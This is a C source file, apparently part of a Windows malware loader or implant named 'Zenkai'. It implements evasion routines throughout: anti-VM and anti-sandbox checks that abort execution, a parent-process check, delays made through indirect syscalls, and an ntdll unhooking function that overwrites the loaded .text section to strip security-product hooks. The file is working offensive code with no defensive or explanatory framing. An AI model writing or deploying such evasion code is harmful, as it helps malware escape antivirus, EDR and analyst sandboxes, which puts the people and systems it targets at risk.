#include "Common.h"
#include <stdio.h>

void SecureZero(void* p, size_t n)
{
    volatile unsigned char* v = (volatile unsigned char*)p;
    while (n--) *v++ = 0;
}

void ZenkaiSleep(void)
{
#if ZENKAI_SLEEP_MS > 0
    LARGE_INTEGER li;
    li.QuadPart = -((LONGLONG)ZENKAI_SLEEP_MS * 10000LL);
    INITIALIZE_SYSCALL(g_Syscalls.ntDelayExecution);
    (VOID)INVOKE_SYSCALL((ULONG_PTR)FALSE, &li);
#endif
}

static BOOL ZenkaiCheckHypervisor(void)
{
    unsigned int ecx = 0;
    __asm__ __volatile__("cpuid" : "=c"(ecx) : "a"(1) : "ebx", "edx");
    return (ecx & (1u << 31)) ? FALSE : TRUE; // FALSE = hypervisor bit set
}

static BOOL ZenkaiCheckParentProcess(void)
{
    PROCESS_BASIC_INFORMATION pbi = { 0 };
    ULONG    uRet = 0;
    NTSTATUS st;
    INITIALIZE_SYSCALL(g_Syscalls.ntQueryInformationProcess);
    st = (NTSTATUS)INVOKE_SYSCALL(NtCurrentProcess(), (ULONG_PTR)ProcessBasicInformation, &pbi, (ULONG_PTR)sizeof(pbi), &uRet);
    if (!NT_SUCCESS(st)) return FALSE;
    return (pbi.InheritedFromUniqueProcessId != 0) ? TRUE : FALSE;
}

static BOOL ZenkaiCheckSandbox(void)
{
    // Registry-free: scan our own PEB module list for known sandbox DLLs.
    if (GetModuleHandleH(0x6FEC47C1)) return FALSE; // SbieDll.dll / sbiedll.dll
    if (GetModuleHandleH(0x049A4A30)) return FALSE; // vmcheck.dll
    return TRUE;
}

BOOL ZenkaiRunHelpers(void)
{
#if ZENKAI_ANTIVM
    if (!ZenkaiCheckHypervisor()) return FALSE;
#endif
#if ZENKAI_PARENT_CHECK
    if (!ZenkaiCheckParentProcess()) return FALSE;
#endif
#if ZENKAI_ANTISANDBOX
    if (!ZenkaiCheckSandbox()) return FALSE;
#endif
    return TRUE;
}

BOOL ZenkaiUnhookNtdll(void)
{
    HMODULE hNtdll = GetModuleHandleH(CRC32B_NTDLLDLL);
    WCHAR   wszPath[MAX_PATH] = { 0 };
    PBYTE   pFile = NULL;
    FILE*   fp = NULL;
    IMAGE_DOS_HEADER*    pDos = NULL;
    IMAGE_NT_HEADERS*    pNt  = NULL;
    IMAGE_SECTION_HEADER* pSec = NULL;
    ULONG   i = 0, dwRaw = 0, dwRva = 0, dwSize = 0, uOld = 0;
    PVOID   pVa = NULL;
    SIZE_T  sSize = 0;
    long    lSize = 0;
    BOOL    bOk = FALSE;

    if (!hNtdll || !GetModuleInfoFromHandle(hNtdll, NULL, wszPath)) return FALSE;

    if (!(fp = _wfopen(wszPath, L"rb"))) return FALSE;
    if (fseek(fp, 0, SEEK_END) != 0) goto _DONE;
    lSize = ftell(fp);
    if (lSize <= 0) goto _DONE;
    if (fseek(fp, 0, SEEK_SET) != 0) goto _DONE;
    if (!(pFile = (PBYTE)malloc((size_t)lSize))) goto _DONE;
    if (fread(pFile, 1, (size_t)lSize, fp) != (size_t)lSize) goto _DONE;

    pDos = (IMAGE_DOS_HEADER*)pFile;
    if (pDos->e_magic != IMAGE_DOS_SIGNATURE) goto _DONE;
    pNt = (IMAGE_NT_HEADERS*)(pFile + pDos->e_lfanew);
    if (pNt->Signature != IMAGE_NT_SIGNATURE) goto _DONE;

    pSec = IMAGE_FIRST_SECTION(pNt);
    for (i = 0; i < pNt->FileHeader.NumberOfSections; i++)
    {
        if (memcmp(pSec[i].Name, ".text", 5) != 0) continue;

        dwRva  = pSec[i].VirtualAddress;
        dwSize = pSec[i].Misc.VirtualSize;
        dwRaw  = pSec[i].PointerToRawData;

        pVa   = (PVOID)((ULONG_PTR)hNtdll + dwRva);
        sSize = dwSize;

        // RW -> copy fresh bytes -> RX. Never RWX.
        INITIALIZE_SYSCALL(g_Syscalls.ntProtectVirtualMemory);
        if (!NT_SUCCESS((NTSTATUS)INVOKE_SYSCALL(NtCurrentProcess(), &pVa, &sSize, PAGE_READWRITE, &uOld)))
            goto _DONE;
        memcpy((PVOID)((ULONG_PTR)hNtdll + dwRva), pFile + dwRaw, dwSize);
        pVa   = (PVOID)((ULONG_PTR)hNtdll + dwRva);
        sSize = dwSize;
        INITIALIZE_SYSCALL(g_Syscalls.ntProtectVirtualMemory);
        (VOID)INVOKE_SYSCALL(NtCurrentProcess(), &pVa, &sSize, PAGE_EXECUTE_READ, &uOld);
        bOk = TRUE;
        break;
    }

_DONE:
    if (pFile) free(pFile);
    if (fp) fclose(fp);
    return bOk;
}
